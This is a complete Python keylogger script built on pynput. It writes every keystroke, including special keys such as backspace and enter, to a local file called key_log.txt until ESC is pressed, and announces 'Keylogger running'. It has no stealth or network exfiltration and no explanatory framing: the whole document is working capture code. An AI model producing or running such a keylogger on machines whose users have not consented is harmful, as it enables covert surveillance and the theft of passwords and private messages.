from pynput import keyboard
import datetime

log_file = "key_log.txt"

def on_press(key):
    with open(log_file, "a") as f:
        try:
            # normal keys
            f.write(key.char)
        except AttributeError:
            # special keys
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("[TAB]")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            else:
                f.write(f"[{key.name.upper()}]")

def on_release(key):
    if key == keyboard.Key.esc:  # stop with ESC
        return False

with open(log_file, "a") as f:
    f.write("\n--- Logging started ---\n")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    print("Keylogger running... (Press ESC to stop)")
    listener.join()

with open(log_file, "a") as f:
    f.write("\n--- Logging ended ---\n")
